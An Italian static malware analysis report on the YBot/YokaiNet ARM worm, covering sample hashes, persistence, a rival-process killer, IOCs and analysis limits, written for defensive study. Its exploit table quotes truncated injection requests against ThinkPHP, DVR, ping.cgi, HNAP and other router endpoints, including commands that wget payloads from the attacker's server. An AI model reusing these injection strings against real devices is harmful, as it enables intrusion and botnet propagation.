# 56 — YBot / YokaiNet: bot ARM con scanner multi-exploit e killer di concorrenti

Analisi solo statica (2026-12-22): nessun campione eseguito, nessun server contattato.

## Campioni

| File | Dimensione | SHA-256 |
|---|---:|---|
| `36a1c77e0f5b1918_http_ax1fTUCN5iyx7ARj584fO7RKbp8k3B2nvUDxeUPrOReAxE2m` | 551248 B | `36a1c77e0f5b19188e525e414ccf748a2892de6a66a2aef116b726183423f2e7` |
| `9b4a557c82914a05_http_ax1fTUCN5iyx7ARj584fO7RKbp8k3B2nvUDxeUPrOReAxE2m` | 546656 B | `9b4a557c82914a0577c55bbe1c8fdd7fbfe4ced3ba971b60f088dd7d37c543bd` |

Il nome del file sul sensore (`ax1fTUCN…`) è il percorso casuale con cui l'attaccante serviva il binario da `net[.]zongkun[.]cc`. Nel seguito: **A** = `36a1c77e…` (551.248 B), **B** = `9b4a557c…` (546.656 B).

## Cos'è

ELF ARM EABI5 a 32 bit, statico, strippato (glibc linkata dentro). Il codice usa i nomi **YBot** (killer: `(YBot/Killer) >> killed rival pid=%d exe=%s cmd=%s`) e **YokaiNet** (servizio `yokainet`, descrizione "YokaiNet Agent"). È un bot di tipo Mirai/worm: scansiona Internet con un lavoro per ogni exploit e fa scaricare il proprio binario da un server di payload.

## Exploit incorporati (percorsi e vettori nelle stringhe)

| Vettore | Richiesta | Tag nel comando |
|---|---|---|
| ThinkPHP RCE | `/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=shell_exec…` | `thinkphp.se…` (file `/tmp/.YBot`) |
| Linksys/Cisco `tmUnblock.cgi` | `POST /tmUnblock.cgi` con `cd /tmp; … YkNet.mpsl … asus.selfrep` | `asus.selfrep` |
| D-Link HNAP | `POST /HNAP1/` con `SOAPAction …/HNAP1/` + comando | `hnap.selfrep` (`YkNet.mips`) |
| GPON | `POST /GponForm/diag_Form?images/` | — |
| DVR "jaws" | `GET /shell?cd+/tmp;rm+-rf+*;wget+…` | file `/tmp/jaws` |
| `ping.cgi` | `GET /ping.cgi?pingIpAddress=google.fr;wget…` | file `/tmp/jno` |
| Realtek UPnP | `POST /picsdesc.xml` (AddPortMapping, descrizione "syncthing") | `adb` in `/var/dev` |
| Huawei | `POST /ctrlt/DeviceUpgrade_1` | — |
| TR-064 (porta 7547) | `POST /UD/act?1` SetNTPServers, `User-Agent: r00ts3c-owned-you` | — |
| Zyxel/Billion | `XWebPageName=diag&diag_action=ping…` | file `/tmp/gaf` |
| ViewLog.asp, altri | `POST /cgi-bin/ViewLog.asp` | — |

Ogni comando scarica da `net[.]zongkun[.]cc` un percorso lungo e casuale (64+ caratteri) e lo salva come `YkNet.arm7`, `YkNet.mpsl`, `YkNet.mips`, `.YBot` ecc. Questo indica build per più architetture sullo stesso server, ma qui è stata catturata solo quella ARM.

## Persistenza (solo in A)

Copia in `/usr/local/bin/.ybotd`, `/var/tmp/.ybotd` o `/tmp/.ybotd`, file PID `/var/tmp/.ybotd.pid`, e riavvio da: crontab (`/var/spool/cron/crontabs/root`, `/etc/cron.d/yokainet`, `@reboot`), unit systemd `yokainet.service` (`Environment=YOKAINET_NO_DAEMON=1`), script SysV `S99yokainet` e `/etc/init.d/yokainet`, OpenRC `/etc/runlevels/default/yokainet`, `/etc/local.d/yokainet.start`. **B** contiene solo 3 delle 16 occorrenze di `yokainet` di A: è la versione senza questi installatori.

## Killer e controllo di istanza

Il killer cerca processi con eseguibile in `/tmp`, `/dev/shm` o `(deleted)` e li termina; le stringhe includono un elenco di nomi di processi legittimi (`agent`, `supervisor`, `docker`, `containerd`, `dbused`, `httpd`, `telnetd`…) che sembra una whitelist (ipotesi: la logica non è stata ricostruita per intero). Il `main` tenta `connect` e poi `bind/listen` su `127.0.0.1:41937` per evitare istanze doppie (ipotesi). Esiste un'altra stringa con una chiave statica `YokaiNet-Key-…` passata a una funzione ausiliaria (`0x1fbe0`) prima del ciclo principale; il valore non è riportato e lo scopo non è determinato.

## Comando e controllo

**Non trovato.** Nel binario non compaiono host o IP di C2, solo il server dei payload. Il comportamento osservato è quello di un worm che si autopropaga; un canale di comando potrebbe essere cifrato o assente. Non verificato.

## Relazioni

Il payload di `kworkerd-rcu` della cartella 48 (decifrato oggi) ha scanner con gli stessi nomi di vettore (`dlink`, `gpon80/443`, `hnap`, `huawei`, `jaws`, `realtek`, `thinkphp`, `tr064`, `zyxel`). Server di payload e nomi dei file sono però diversi (`net[.]zongkun[.]cc` contro `78[.]154[.]103[.]33`). Ipotesi di codice o kit condiviso: non provata.

## Decompilazione

| File | Contenuto |
|---|---|
| `decompiled/ybot_app.c` | 114 funzioni del codice applicativo (indirizzi `0x10000`–`0x21000`) di A |
| `decompiled/ybot_completo.c.xz` | tutte le 882 funzioni (include la libc statica), compresso con `xz -9e` |
| `decompiled/ybot.indice_funzioni.tsv` | indirizzo, righe, nome |

## IOC

`net[.]zongkun[.]cc` (host dei payload); file `/tmp/.YBot`, `/tmp/YkNet.*`, `/usr/local/bin/.ybotd`, `/var/tmp/.ybotd`, `/etc/init.d/yokainet`; `User-Agent: r00ts3c-owned-you`; `127[.]0[.]0[.]1:41937`.

## Limiti

Binari strippati; funzioni senza nome (`FUN_…`). Catturata solo la build ARM. Non è stato scaricato nulla da `net[.]zongkun[.]cc`. Il canale di comando non è stato identificato.
